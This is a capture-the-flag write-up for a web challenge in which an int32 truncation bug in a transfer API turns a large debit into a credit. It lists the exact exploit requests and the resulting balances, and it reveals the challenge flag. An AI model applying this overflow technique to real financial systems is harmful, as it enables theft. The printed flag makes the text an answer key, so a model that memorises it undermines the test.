# integer-boundary (web, 200)

## Writeup
**Discrepancy:** `/api/quote` computes the exposure `amount_cents*installments + fee(47)` with exact (big) integers
(quote of 10000.00 x 5000 -> 5000000047, "declined"), while `/api/transfer` debits the player with a
**signed int32-truncated** total. If the total is in [2^31, 2^32) it becomes negative, passes the
"affordable" check, and *credits* the player `2^32 - total`.
Input strings are strictly parsed (no exponents/commas/>2 decimals), so the bug is purely arithmetic.
Other constraints: partner recipient balance must stay <= merchant_cap (amount <= ~7017.77), treasury must reach vault_floor.

**Exploit** (thresholds from `/api/accounts`: target 3008303192..3009303192, start balance 1000):
1. `POST /api/transfer {"to":"treasury","amount":"10000.00","installments":"2791"}` -> total 2791000047 -> wraps to -1503967249 -> player 1503968249, treasury 901000000 (>= floor).
2. `POST /api/transfer {"to":"partner","amount":"7000.00","installments":"3986"}` -> total 2790200047 -> player 3008735498 (in window).
3. `GET /api/flag` -> flag. (A first partner attempt with 10000.00 is rejected by the merchant cap.)

Flag: `LISATHON{int32_tru8cati0n_bYp4ss3d_th3_AI_r1sk_g4te}`

Reproduce: `python3 solve.py` (needs a fresh session; ~6 requests). Decoy flags in headers/HTML comments were ignored.
